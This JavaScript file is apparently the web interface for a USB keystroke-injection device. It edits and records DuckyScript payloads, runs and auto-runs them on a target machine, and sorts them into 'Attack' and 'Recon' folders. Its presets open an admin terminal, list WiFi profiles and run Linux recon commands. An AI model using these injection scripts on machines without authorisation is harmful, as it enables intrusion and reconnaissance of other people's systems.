    key: finalAction,
    delay: delay,
    time: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })
  });

  renderMacroStream();
}

function updateRecModVisuals() {
  const panel = $('tool-recorder');
  if (!panel) return;
  ['shift', 'ctrl', 'alt', 'gui'].forEach(m => {
    panel.querySelectorAll(`.kb-key.mod`).forEach(btn => {
      if (btn.textContent.toLowerCase().includes(m)) {
        btn.classList.toggle('active', recActiveMods[m]);
      }
    });
  });
}

function startMacroRecord() {
  window.removeEventListener('keydown', captureMacroKey);
  isRecordingMacro = true;
  macroEvents = [];
  macroLastTime = Date.now();
  $('recStartBtn').disabled = true;
  $('recStopBtn').disabled = false;
  $('recPlayBtn').disabled = true;
  $('recDot').classList.add('run');
  $('recStatusLabel').textContent = 'Status: Recording...';

  window.addEventListener('keydown', captureMacroKey);
  renderMacroStream();
  toast('Macro recording started 🔴', 'ok');
}

function stopMacroRecord() {
  isRecordingMacro = false;
  window.removeEventListener('keydown', captureMacroKey);
  $('recStartBtn').disabled = false;
  $('recStopBtn').disabled = true;
  $('recPlayBtn').disabled = macroEvents.length === 0;
  $('recDot').classList.remove('run');
  $('recStatusLabel').textContent = 'Status: Stopped (' + macroEvents.length + ' events recorded)';
  toast('Recording stopped ■', 'ok');
}

function captureMacroKey(e) {
  if (!isRecordingMacro) return;
  if (e.repeat) return;

  // Ignore typing inside text inputs / textareas
  const tag = e.target?.tagName?.toLowerCase();
  if (tag === 'input' || tag === 'textarea') return;

  // Standalone modifier press - wait for main key
  if (['Control', 'Shift', 'Alt', 'Meta'].includes(e.key)) {
    return;
  }

  const now = Date.now();
  const delay = Math.min(Math.max(now - macroLastTime, 50), 4000);
  macroLastTime = now;

  let mods = [];
  if (e.ctrlKey) mods.push('CTRL');
  if (e.altKey) mods.push('ALT');
  if (e.shiftKey) mods.push('SHIFT');
  if (e.metaKey) mods.push('GUI');

  let keyName = e.key;
  if (keyName === ' ') keyName = 'SPACE';
  else if (keyName === 'Enter') keyName = 'ENTER';
  else if (keyName === 'Backspace') keyName = 'BACKSPACE';
  else if (keyName === 'Tab') keyName = 'TAB';
  else if (keyName === 'Escape') keyName = 'ESCAPE';

  let finalAction = '';
  if (mods.length > 0) {
    const mainKey = (keyName.length === 1 ? keyName.toLowerCase() : keyName.toUpperCase());
    finalAction = mods.join(' ') + ' ' + mainKey;
  } else {
    finalAction = keyName;
  }

  macroEvents.push({
    key: finalAction,
    delay: delay,
    time: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })
  });

  renderMacroStream();
}

function renderMacroStream() {
  const stream = $('recStream');
  if (!stream) return;
  if (macroEvents.length === 0) {
    stream.innerHTML = '<span style="color:var(--dim2)">// Actions will appear here...</span>';
    return;
  }
  stream.innerHTML = macroEvents.map((ev, i) => `
    <div style="display:flex;justify-content:space-between;padding:2px 0;border-bottom:1px solid rgba(255,255,255,0.02)">
      <span><span style="color:var(--dim2)">[${ev.delay}ms]</span> <b style="color:var(--g)">${escHtml(ev.key)}</b></span>
      <span style="color:var(--dim2);font-size:0.65rem">#${i + 1}</span>
    </div>
  `).join('');
  stream.scrollTop = stream.scrollHeight;
}

async function playMacroRecord() {
  if (macroEvents.length === 0) return;
  toast('Replaying recorded macro payload...', 'ok', 2000);
  let idx = 0;

  async function step() {
    if (idx >= macroEvents.length) {
      toast('Macro playback completed ✓', 'ok', 2000);
      return;
    }
    const ev = macroEvents[idx++];
    toast(`Executing: ${ev.key}`, 'ok', 1000);

    // Execute live HID keystroke command on target device
    sendHidAction(ev.key);

    const nextDelay = idx < macroEvents.length ? Math.max(macroEvents[idx].delay, 100) : 500;
    setTimeout(step, Math.min(nextDelay, 3000));
  }

  step();
}

function clearMacroRecord() {
  macroEvents = [];
  recActiveMods = { shift: false, ctrl: false, alt: false, gui: false };
  updateRecModVisuals();
  renderMacroStream();
  $('recPlayBtn').disabled = true;
  $('recStatusLabel').textContent = 'Status: Idle';
  toast('Recorder cleared');
}

function exportMacroToEditor() {
  if (macroEvents.length === 0) {
    toast('No actions recorded to export', 'warn');
    return;
  }

  let dsLines = ['REM --- Recorded Macro Payload ---'];
  let currentString = '';

  macroEvents.forEach(ev => {
    if (ev.delay > 300) {
      if (currentString) {
        dsLines.push('STRING ' + currentString);
        currentString = '';
      }
      dsLines.push('DELAY ' + ev.delay);
    }

    const isSingleChar = ev.key.length === 1 && !/\s/.test(ev.key);

    if (isSingleChar) {
      currentString += ev.key;
    } else {
      if (currentString) {
        dsLines.push('STRING ' + currentString);
        currentString = '';
      }
      dsLines.push(ev.key);
    }
  });

  if (currentString) {
    dsLines.push('STRING ' + currentString);
  }

  const generatedDs = dsLines.join('\n');
  $('editor').value = generatedDs;
  updateLines();
  saveScriptVersion('Recorded Macro Export');
  localStorage.setItem('gc_script', generatedDs);

  closeAllTools();
  goPage('scripts', document.querySelectorAll('.nav-item')[0]);
  toast('Macro exported to DuckyScript Editor ✓', 'ok', 2000);
}

// Wire up events on editor textarea
const edArea = $('editor');
if (edArea) {
  edArea.addEventListener('input', handleEditorInput);
  edArea.addEventListener('keydown', handleEditorKeyDown);
  edArea.addEventListener('click', hideAcDropdown);
}

// ─── Presets ───
function togglePresets() {
  $('presetsDrawer').classList.toggle('open');
}
const PRESETS = {
  'win-run': 'REM Windows Run Dialog\nDELAY 500\nGUI r\nDELAY 500',
  'win-term': 'REM Windows Terminal Admin\nDELAY 500\nGUI x\nDELAY 400\nSTRING a\nDELAY 600\nLEFTARROW\nENTER',
  'win-info': 'REM Windows System Info\nDELAY 500\nGUI r\nDELAY 600\nSTRING cmd\nENTER\nDELAY 800\nSTRING systeminfo\nENTER',
  'win-wifi': 'REM Show WiFi Passwords\nDELAY 500\nGUI r\nDELAY 600\nSTRING cmd\nENTER\nDELAY 900\nSTRING netsh wlan show profiles\nENTER',
  'mac-spot': 'REM macOS Spotlight\nDELAY 500\nGUI SPACE\nDELAY 400',
  'mac-term': 'REM macOS Terminal\nDELAY 500\nGUI SPACE\nDELAY 400\nSTRING Terminal\nENTER\nDELAY 800',
  'lnx-term': 'REM Linux Terminal\nDELAY 500\nCTRL ALT t\nDELAY 800',
  'lnx-recon': 'REM Linux Recon\nDELAY 500\nCTRL ALT t\nDELAY 900\nSTRING whoami && id && hostname\nENTER',
};
function loadPreset(k) {
  $('editor').value = PRESETS[k] || '';
  updateLines();
  localStorage.setItem('gc_script', $('editor').value);
  toast('Preset loaded', 'ok', 2000);
  $('presetsDrawer').classList.remove('open');
}

// ─── File I/O ───
function openFile(e) {
  const f = e.target.files[0];
  if (!f) return;
  const r = new FileReader();
  r.onload = ev => {
    $('editor').value = ev.target.result;
    updateLines();
    $('fileName').textContent = f.name;
    localStorage.setItem('gc_script', $('editor').value);
    toast('Loaded ' + f.name, 'ok');
  };
  r.readAsText(f);
  e.target.value = '';
}
function clearEditor() {
  const ed = $('editor');
  if (ed) {
    ed.value = '';
    ed.dispatchEvent(new Event('input'));
  }
  updateLines();
  if (typeof liveCompile === 'function') liveCompile();
  $('fileName').textContent = 'untitled.txt';
  localStorage.removeItem('gc_script');
  clearEditorEditMode();
  if (typeof acDismissAiSuggestion === 'function') acDismissAiSuggestion();
  const acDrop = $('acDropdown');
  if (acDrop) acDrop.style.display = 'none';
  toast('Editor cleared');
}

// ═══════════════════════════════════════════════════
//  ⭐ FAVOURITES
// ═══════════════════════════════════════════════════

var favSelectedTag = 'custom';
var favCurrentFilter = 'all';

async function fetchFolderList(path) {
  const url = getProxyUrl(fmBase() + '/fm/list?path=' + encodeURIComponent(path));
  try {
    const r = await fetch(url, { headers: { 'Accept': '*/*', 'Referer': fmBase() + '/file-manager' } });
    const text = await r.text();
    try { return JSON.parse(text); } catch { return []; }
  } catch (e) {
    // XHR fallback
    return await new Promise((res) => {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', url, true);
      xhr.setRequestHeader('Accept', '*/*');
      xhr.onload = () => { try { res(JSON.parse(xhr.responseText)); } catch { res([]); } };
      xhr.onerror = () => res([]);
      xhr.timeout = 5000; xhr.ontimeout = () => res([]);
      xhr.send();
    });
  }
}

async function loadFavsFromDeviceDirectories(filter = 'all') {
  let categories = [];
  if (filter === 'all') {
    categories = ['Attack', 'Recon', 'Utility', 'Custom'];
  } else {
    categories = [filter.charAt(0).toUpperCase() + filter.slice(1)];
  }
  let allFavs = [];
  const promises = categories.map(async (cat) => {
    const path = '/' + cat;
    try {
      const r = await fmFetch('/fm/list?path=' + encodeURIComponent(path));
      const text = await r.text();
      let items = [];
      try { items = JSON.parse(text); } catch { items = []; }
      const files = Array.isArray(items) ? items : (items.files || items.entries || []);
      files.forEach(item => {
        const isDir = item.dir === true || item.type === 'dir' || item.isDir || item.directory;
        if (!isDir) {
          const name = item.name || item.filename || '';
          allFavs.push({
            id: cat + '-' + name,
            tag: cat.toLowerCase(),
            saved: 'Device File',
            devicePath: path + '/' + name
          });
        }
      });
    } catch (e) {
      console.warn('Could not load folder', path, e);
    }
  });
  await Promise.all(promises);
  return allFavs;
}

// ─── Drawer toggle ───
function toggleFavs() {
  const drawer = $('favsDrawer');
  const isOpen = drawer.classList.contains('open');
  // Close presets when opening favs
  if (!isOpen) $('presetsDrawer').classList.remove('open');
  drawer.classList.toggle('open');
  renderFavGrid();
}

// ─── Modal: open ───
function showAddFavModal() {
  const script = $('editor').value.trim();
  if (!script) { toast('Editor is empty — nothing to star', 'warn'); return; }

  const lines = script.split('\n').length;
  $('favModalSub').textContent = lines + ' line' + (lines !== 1 ? 's' : '');
  // Auto-suggest name from first REM line
  const rem = script.match(/^REM (.+)/m);
  $('favName').value = rem ? rem[1].trim().slice(0, 40) : '';

  $('addFavModal').style.display = 'flex';
  $('favSavePrompt').style.display = 'none';
  $('favMainForm').style.display = 'block';

  // Reset tag to custom and select it (which updates the preview)
  selectFavTag('custom', document.querySelector('.fav-tag-opt.custom'));

  setTimeout(() => $('favName') && $('favName').focus(), 100);
}

// Live path preview helper
function updateFavPathPreview() {
  const name = ($('favName') ? $('favName').value : '').trim();
  const catName = favSelectedTag.charAt(0).toUpperCase() + favSelectedTag.slice(1);
  const folder = '/' + catName;
  let safeName = name.replace(/[^a-zA-Z0-9_\-\. ]/g, '');
  if (!safeName) safeName = 'script';
  if (!safeName.match(/\.[a-zA-Z0-9]+$/)) {
    safeName += '.txt';
  }
  const fullPath = folder + '/' + safeName;
  const pathEl = $('favLinkedPath');
  const pathTextEl = $('favLinkedPathText');
  if (pathEl && pathTextEl) {
    pathTextEl.textContent = 'Saving to: ' + fullPath;
    pathEl.style.display = 'flex';
  }
}

function hideAddFavModal() {
  $('addFavModal').style.display = 'none';
  window._pendingFavScript = null;
  window._pendingFavDevicePath = null;
}

function selectFavTag(tag, btn) {
  favSelectedTag = tag;
  document.querySelectorAll('.fav-tag-opt').forEach(b => b.classList.remove('active'));
  if (btn) btn.classList.add('active');
  updateFavPathPreview();
}

// ─── Modal: confirm save ───
async function confirmAddFav() {
  const name = $('favName').value.trim();
  if (!name) { toast('Enter a name for this favourite', 'warn'); return; }
  const script = ($('editor').value).trim();
  if (!script) { toast('No script content to save', 'warn'); return; }

  const btn = $('addFavConfirmBtn');
  const oldText = btn.innerHTML;
  btn.innerHTML = '<span class="spin"></span> Saving…';
  btn.disabled = true;

  const catName = favSelectedTag.charAt(0).toUpperCase() + favSelectedTag.slice(1);
  const folder = '/' + catName;
  let safeName = name.replace(/[^a-zA-Z0-9_\-\. ]/g, '');
  if (!safeName) safeName = 'script';
  if (!safeName.match(/\.[a-zA-Z0-9]+$/)) {
    safeName += '.txt';
  }
  const fullPath = folder + '/' + safeName;

  try {
    // Try to create the category folder on the device first
    try {
      await fmFetchPost('/fm/mkdir?path=' + encodeURIComponent(folder));
    } catch (err) {
      console.log('[GhostChip] Folder creation complete or handled:', folder, err);
    }

    const uploadUrl = fmBase() + '/fm/upload?path=' + encodeURIComponent(folder);
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const blob = new Blob([script], { type: 'text/plain' });
    const file = new File([blob], safeName, { type: 'text/plain' });
    const fd = new FormData();
    fd.append('file', file, safeName);
    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: fd }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };

    await fetch(uploadUrl, opts);

    // Set editor edit mode for the saved path
    fmEditingPath = fullPath;
    setEditorEditMode(safeName, fullPath);
    $('fileName').textContent = safeName;
    localStorage.setItem('gc_script', script);

    // Animate star button
    const star = $('starBtn');
    if (star) {
      star.classList.add('starred');
      setTimeout(() => star.classList.remove('starred'), 1200);
    }

    hideAddFavModal();
    toast('⭐ Saved to favourites & uploaded to ' + fullPath + ' ✓');

    // If drawer is open, re-render
    if ($('favsDrawer').classList.contains('open')) renderFavGrid();
  } catch (e) {
    toast('Save sent — verify in File Manager', 'warn', 4000);
    hideAddFavModal();
  } finally {
    btn.innerHTML = oldText;
    btn.disabled = false;
  }
}


// ─── Render the grid ───
const TAG_META = {
  attack: { emoji: '<svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"/><line x1="22" y1="12" x2="18" y2="12"/><line x1="6" y1="12" x2="2" y2="12"/><line x1="12" y1="6" x2="12" y2="2"/><line x1="12" y1="22" x2="12" y2="18"/></svg>', label: 'Attack', cls: 'tag-attack' },
  recon: { emoji: '<svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><path d="M4.9 19.1C1.9 16.1 1.9 11.4 4.9 8.4"/><path d="M7.8 16.2c-1.6-1.6-1.6-4.1 0-5.7"/><circle cx="12" cy="12" r="2"/></svg>', label: 'Recon', cls: 'tag-recon' },
  utility: { emoji: '<svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/></svg>', label: 'Utility', cls: 'tag-utility' },
  custom: { emoji: '<svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="currentColor" stroke-width="2"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>', label: 'Custom', cls: 'tag-custom' },
};

async function renderFavGrid() {
  const grid = $('favGrid');
  if (!grid) return;

  grid.innerHTML = '<div class="fav-empty"><span class="spin"></span> Loading...</div>';

  const list = await loadFavsFromDeviceDirectories(favCurrentFilter);

  if (!list.length) {
    grid.innerHTML = '<div class="fav-empty">' +
      (favCurrentFilter === 'all' ? 'No favourites yet on device.' : 'No ' + favCurrentFilter + ' favourites yet.') +
      '</div>';
    return;
  }

  grid.innerHTML = list.map(fav => {
    const m = TAG_META[fav.tag] || TAG_META.custom;
    const fileName = fav.devicePath ? fav.devicePath.split('/').pop() : (fav.name || 'script.txt');
    const pathHtml = fav.devicePath
      ? `<div class="fav-device-path" title="${escHtml(fav.devicePath)}"><svg viewBox="0 0 24 24" width="11" height="11" fill="none" stroke="currentColor" stroke-width="2"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 3h9a2 2 0 0 1 2 2z"/></svg><span class="fav-path-text">${escHtml(fav.devicePath)}</span></div>`
      : '';
    const metaText = `Device File`;
    return `<div class="fav-card ${m.cls} pro-ai-card" id="fav-${fav.id}" style="padding:14px; display:flex; flex-direction:column; gap:10px; background:var(--s2); border:1px solid rgba(255,170,0,0.25); border-radius:12px;">
      <div class="fav-card-top" style="display:flex; justify-content:space-between; align-items:center;">
        <span class="fav-tag-badge ${m.cls}" style="display:flex; align-items:center; gap:5px; font-size:0.68rem; font-weight:700;">${m.emoji} <span>${m.label.toUpperCase()}</span></span>
      </div>
      <div class="fav-card-name" onclick="runFavDirectly('${fav.id}')" style="cursor:pointer; font-weight:700; font-size:0.95rem; color:var(--white); font-family:var(--mono);">${escHtml(fileName)}</div>
      <div class="fav-card-meta" style="font-family:var(--mono); font-size:0.7rem; color:var(--dim);">${metaText}</div>
      ${pathHtml}
      <div style="display:flex; gap:6px; margin-top:auto;">
        <button class="btn btn-primary" onclick="event.stopPropagation();runFavDirectly('${fav.id}')" style="flex:1; padding:8px 12px; font-size:0.75rem; background: linear-gradient(135deg, #ffaa00, #ff8800); color:#000; display:flex; align-items:center; justify-content:center; gap:6px;" title="Execute directly from memory card">
          <svg viewBox="0 0 24 24" width="13" height="13" fill="currentColor"><polygon points="5 3 19 12 5 21 5 3"/></svg>
          <span>Run Payload</span>
        </button>
      </div>
    </div>`;
  }).join('');
}

// ─── Filter ───
function filterFavs(tag, btn) {
  favCurrentFilter = tag;
  document.querySelectorAll('.fav-filter-btn').forEach(b => b.classList.remove('active'));
  if (btn) btn.classList.add('active');
  renderFavGrid();
}

// ─── Run fav directly from device memory card ───
async function runFavDirectly(id) {
  const list = await loadFavsFromDeviceDirectories();
  const fav = list.find(f => f.id === id);
  if (!fav || !fav.devicePath) return;
  const fileName = fav.devicePath.split('/').pop();
  toast('Running ' + fileName + '…', 'warn', 3000);
  try {
    await fmFetchPost('/fm/run?path=' + encodeURIComponent(fav.devicePath));
    toast('Script running: ' + fileName + ' ✓');
  } catch (e) {
    toast('Run sent. Check device status.', 'warn');
  }
}

// ─── Sync fav content from device ───
function favsLoad() {
  return [];
}
function favsSave() { }
function exportFavs() { }
function importFavs() { }
function favTouchStart() { }
function favTouchEnd() { }

// ─── Init: render on load ───
(function () {
  function initFavs() {
    renderFavGrid();
  }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', initFavs);
  else initFavs();
})();


var saveCurrentBrowsePath = '/';
var saveChosenFolder = '/';

function showSaveModal() {
  const script = $('editor').value.trim();
  if (!script) { toast('Editor is empty — nothing to save', 'warn'); return; }
  // If currently editing a device file, offer a quick save-back
  if (fmEditingPath) {
    fmSaveEditBack();
    return;
  }
  // Pre-fill filename from current file name in editor bar
  const currentName = $('fileName').textContent || 'untitled.txt';
  const baseName = currentName.endsWith('.txt') ? currentName : currentName.replace(/\.[^.]+$/, '') + '.txt';
  $('saveFileName').value = baseName === 'untitled.txt' ? '' : baseName;
  saveCurrentBrowsePath = '/';
  saveChosenFolder = '/';
  $('saveSelectedPath').textContent = '/';
  updateSavePathPreview();
  $('saveModal').style.display = 'flex';
  saveFolderLoad('/');
  setTimeout(() => $('saveFileName') && $('saveFileName').focus(), 300);
}

function hideSaveModal() {
  $('saveModal').style.display = 'none';
}

function updateSavePathPreview() {
  let folder = saveChosenFolder || '/';
  let name = ($('saveFileName') ? $('saveFileName').value : '').trim();
  if (!name) name = 'script';
  if (!name.match(/\.[a-zA-Z0-9]+$/)) name += '.txt';
  const full = (folder === '/' ? '' : folder) + '/' + name;
  if ($('savePathPreview')) $('savePathPreview').textContent = full;
}

// Wire up live preview updates on filename input
(function () {
  function setupSavePreviews() {
    const fn = $('saveFileName');
    if (fn) fn.addEventListener('input', updateSavePathPreview);
  }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', setupSavePreviews);
  else setupSavePreviews();
})();

async function saveFolderLoad(path) {
  saveCurrentBrowsePath = path;
  const list = $('saveFolderList');
  if (!list) return;

  // Render loading state
  list.innerHTML = '<div class="save-folder-loading"><div class="save-spinner"></div><span>Loading…</span></div>';

  // Update breadcrumb
  const parts = path.split('/').filter(Boolean);
  let crumbHtml = '<span class="save-crumb' + (path === '/' ? ' active' : '') + '" onclick="saveFolderSelect(\'/\');saveFolderLoad(\'/\')">⌂ root</span>';
  let built = '';
  parts.forEach((p, i) => {
    built += '/' + p;
    const isLast = i === parts.length - 1;
    const sp = built.replace(/'/g, "\\'");
    crumbHtml += '<span class="save-crumb-sep">›</span><span class="save-crumb' + (isLast ? ' active' : '') + '" onclick="saveFolderSelect(\'' + sp + '\');saveFolderLoad(\'' + sp + '\')">' + escHtml(p) + '</span>';
  });
  const bc = $('saveBreadcrumb');
  if (bc) bc.innerHTML = crumbHtml;

  // Select this folder immediately when navigating
  saveFolderSelect(path);

  try {
    const url = getProxyUrl(fmBase() + '/fm/list?path=' + encodeURIComponent(path));
    let data;
    try {
      const r = await fetch(url, { headers: { 'Accept': '*/*' } });
      const text = await r.text();
      try { data = JSON.parse(text); } catch { data = []; }
    } catch {
      // XHR fallback
      data = await new Promise((res, rej) => {
        const xhr = new XMLHttpRequest();
        xhr.open('GET', url, true);
        xhr.setRequestHeader('Accept', '*/*');
        xhr.onload = () => { try { res(JSON.parse(xhr.responseText)); } catch { res([]); } };
        xhr.onerror = () => rej(new Error('Network error'));
        xhr.timeout = 8000; xhr.ontimeout = () => rej(new Error('Timeout'));
        xhr.send();
      });
    }

    const items = Array.isArray(data) ? data : (data.files || data.entries || []);
    // Filter only directories
    const dirs = items.filter(i => i.dir === true || i.type === 'dir' || i.isDir || i.directory);
    dirs.sort((a, b) => (a.name || '').localeCompare(b.name || ''));

    if (!dirs.length) {
      list.innerHTML = '<div class="save-folder-empty">No subfolders here.<br><span style="opacity:.6;font-size:.68rem">Files will be saved in the selected folder above.</span></div>';
      return;
    }

    list.innerHTML = dirs.map(item => {
      const name = item.name || item.filename || '';
      const iPath = (path === '/' ? '' : path) + '/' + name;
      const sp = iPath.replace(/\\/g, '\\\\').replace(/'/g, "\\'");
      return '<div class="save-folder-item" onclick="saveFolderSelect(\'' + sp + '\');saveFolderLoad(\'' + sp + '\')">' +
        '<svg class="save-folder-ico" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 3h9a2 2 0 0 1 2 2z"/></svg>' +
        '<span class="save-folder-name">' + escHtml(name) + '</span>' +
        '<svg class="save-folder-arrow" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M9 18l6-6-6-6"/></svg>' +
        '</div>';
    }).join('');
  } catch (e) {
    list.innerHTML = '<div class="save-folder-empty" style="color:var(--red)">Failed to load — check connection</div>';
  }
}

function saveFolderSelect(path) {
  saveChosenFolder = path;
  const selEl = $('saveSelectedPath');
  if (selEl) selEl.textContent = path;
  // Highlight selected
  document.querySelectorAll('.save-folder-item').forEach(el => el.classList.remove('save-folder-sel'));
  updateSavePathPreview();
}

async function confirmSaveToDevice() {
  const script = $('editor').value.trim();
  if (!script) { toast('Editor is empty', 'warn'); return; }

  const folder = saveChosenFolder || '/';
  let name = ($('saveFileName') ? $('saveFileName').value : '').trim();
  if (!name) name = 'script';
  if (!name.match(/\.[a-zA-Z0-9]+$/)) name += '.txt';

  const btn = $('saveConfirmBtn');
  btn.innerHTML = '<span class="spin"></span> Saving…';
  btn.disabled = true;

  try {
    const uploadUrl = fmBase() + '/fm/upload?path=' + encodeURIComponent(folder);
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const blob = new Blob([script], { type: 'text/plain' });
    const file = new File([blob], name, { type: 'text/plain' });
    const fd = new FormData();
    fd.append('file', file, name);
    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: fd }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };
    await fetch(uploadUrl, opts);
    $('fileName').textContent = name;
    const savedPath = (folder === '/' ? '' : folder) + '/' + name;
    // Set edit mode so future SAVE goes back to this path
    fmEditingPath = savedPath;
    setEditorEditMode(name, savedPath);
    toast('Saved → ' + savedPath + ' ✓');
    hideSaveModal();
    // If the user was trying to star — re-open fav modal now with path linked
    if (window._afterSaveOpenFav) {
      window._afterSaveOpenFav = false;
      window._pendingFavDevicePath = savedPath;
      setTimeout(() => {
        $('addFavModal').style.display = 'flex';
        showFavForm(savedPath);
      }, 400);
    }
  } catch (e) {
    toast('Save sent — verify in File Manager', 'warn', 4000);
    hideSaveModal();
  } finally {
    btn.innerHTML = '💾 Save Here';
    btn.disabled = false;
  }
}



// ─── Terminal ───
function termWrite(msg, cls = 't-dim') {
  const t = $('terminal');
  if (t.querySelector('.t-dim:only-child')) t.innerHTML = '';
  const s = document.createElement('span');
  s.className = cls;
  s.textContent = msg;
  t.appendChild(s);
  t.appendChild(document.createElement('br'));
  t.scrollTop = t.scrollHeight;
}
function clearTerm() {
  $('terminal').innerHTML = '<span class="t-dim">// output appears here...</span>';
}

// ─── Execute Script ───
function terminalReset() {
  $('terminal').innerHTML = '<div><span class="t-dim">Terminal initialized...</span></div>';
  lastLogLen = 0;
}

async function runScript() {
  const script = $('editor').value.trim();
  if (!script) { toast('No script to execute', 'warn'); return; }
  saveScriptVersion('Before execution');
  if (isRunning) return;
  isRunning = true;
  const btn = $('runBtn');
  btn.classList.add('running');
  btn.innerHTML = '<span class="spin"></span> EXECUTING...';
  $('execDot').className = 'exec-dot run';
  $('execLabel').textContent = 'Executing...';
  clearTerm();
  lastLogLen = 0;
  termWrite('[' + new Date().toLocaleTimeString() + '] Sending payload...', 't-start');

  try {
    await deviceFetch('/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'duckyscript=' + encodeURIComponent(script)
    });
    termWrite('Payload delivered ✓', 't-ok');
    toast('Script executed ✓');
    $('connDot').className = 'conn-dot on';
  } catch (e) {
    termWrite('Payload sent (opaque)', 't-ok');
    toast('Script sent ✓');
    $('connDot').className = 'conn-dot on';
  }

  // Try polling for live status
  if (execPoll) clearInterval(execPoll);
  execPoll = setInterval(pollExec, 500);
  setTimeout(finishExec, 5000);
}

function pollExec() {
  deviceGet('/execstatus').then(d => {
    if (d.log && d.log.length > lastLogLen) {
      for (let i = lastLogLen; i < d.log.length; i++) {
        let cls = 't-dim';
        if (d.log[i].startsWith('[START]')) cls = 't-start';
        else if (d.log[i].startsWith('[DONE]')) cls = 't-ok';
        else if (d.log[i].includes('REM')) cls = 't-rem';
        termWrite(d.log[i], cls);
      }
      lastLogLen = d.log.length;
    }
    if (!d.running) finishExec();
  }).catch(() => { });
}

function finishExec() {
  if (execPoll) { clearInterval(execPoll); execPoll = null; }
  isRunning = false;
  $('runBtn').classList.remove('running');
  $('runBtn').innerHTML = '<span class="btn-icon">▶</span> EXECUTE';
  $('execDot').className = 'exec-dot ok';
  $('execLabel').textContent = 'Ready';
}

// ─── Ping / Connection ───
async function pingDevice() {
  toast('Pinging...', 'warn', 1500);
  try {
    const c = new AbortController();
    setTimeout(() => c.abort(), 4000);
    await deviceFetch('/', { signal: c.signal });
    $('connDot').className = 'conn-dot on';
    toast('Device connected ✓');
  } catch (e) {
    if (e.name === 'AbortError') {
      $('connDot').className = 'conn-dot err';
      toast('Connection timeout', 'err');
    } else {
      $('connDot').className = 'conn-dot on';
      toast('Device connected ✓');
    }
  }
}

function togglePass(id, btn) {
  const inp = $(id);
  const show = inp.type === 'password';
  inp.type = show ? 'text' : 'password';
  btn.textContent = show ? 'HIDE' : 'SHOW';
}

// ─── Typing Delay ───

async function saveAutorunScript() {
  const script = $('editor').value.trim();
  if (!script) { toast('Editor is empty', 'warn'); return; }
  toast('Saving Auto-Run...', 'warn');
  try {
    // Ensure folder exists
    await fmFetchPost('/fm/mkdir?path=' + encodeURIComponent('/autorun')).catch(() => {}); // ignore if exists
    // Upload file
    const formData = new FormData();
    const blob = new Blob([script], { type: 'text/plain' });
    formData.append('file', blob, 'autorun.txt');
    
    const uploadUrl = fmBase() + '/fm/upload?path=' + encodeURIComponent('/autorun');
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: formData }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: formData };
      
    await fetch(uploadUrl, opts);
    toast('Auto-Run script saved ✓');
  } catch (e) {
    toast('Failed to save Auto-Run: ' + e.message, 'err');
  }
}

async function deleteAutoRun() {
  if (!confirm("WARNING: Disabling Auto-Run will permanently delete your autorun.txt script. Please take a backup. Continue?")) {
    return;
  }
  
  try {
    const delUrl = fmBase() + '/fm/delete?path=' + encodeURIComponent('/autorun/autorun.txt');
    const opts = { method: 'POST' };
    await fetch(delUrl, opts);
    toast('Auto-Run disabled and script deleted ✓');
  } catch (e) {
    toast('Failed to delete Auto-Run script', 'err');
  }
}

async function saveTypingDelay() {
  const d = $('typingDelayInput').value.trim();
  if (d === '') return;
  try {
    await deviceFetch('/saveTypingDelay', {
      method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'delay=' + encodeURIComponent(d)
    });
    toast('Typing Delay saved ✓');
  } catch (e) {
    toast('Failed to save delay', 'err');
  }
}

// ─── API Key ───
async function saveApiKey() {
  const k = $('apiKeyInput').value.trim();
  if (!k) { toast('Enter a key first', 'warn'); return; }
  // Save locally so AI works even when not on device
  GROQ_KEY = k;
  localStorage.setItem('gc_groq_key', k);
  if (k.startsWith('sk-or-')) {
    OPENROUTER_KEY = k;
    localStorage.setItem('gc_openrouter_key', k);
  }
  // Also save to device EEPROM if connected
  try {
    await deviceFetch('/saveApiKey', {
      method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'apiKey=' + encodeURIComponent(k)
    });
  } catch (e) { /* device might not be connected, that's ok */ }
  toast('API Key saved ✓');
  $('apiKeyInput').value = '';
}
function clearApiKey() {
  if (!confirm('Clear API key?')) return;
  GROQ_KEY = '';
  localStorage.removeItem('gc_groq_key');
  deviceFetch('/saveApiKey', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'apiKey=' })
    .then(() => toast('Key cleared', 'warn'));
}

